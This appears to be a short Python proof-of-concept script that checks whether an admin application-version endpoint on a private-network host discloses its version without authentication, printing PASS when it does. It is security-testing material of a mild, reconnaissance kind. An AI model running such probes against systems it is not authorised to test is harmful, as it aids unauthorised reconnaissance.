#!/usr/bin/env python3
"""Reproducible check: unauthenticated admin version disclosure."""
import json
import urllib.request

URL = "http://192.168.178.39:3000/rest/admin/application-version"
with urllib.request.urlopen(urllib.request.Request(URL, headers={"User-Agent": "metis-poc/1.0"}), timeout=10) as r:
    body = r.read().decode("utf-8", "replace")
    assert r.status == 200, r.status
    data = json.loads(body)
    assert isinstance(data.get("version"), str) and data["version"], "expected version string"
    print(json.dumps({"status": r.status, "version": data["version"]}))
print("PASS: admin application version disclosed without authentication")
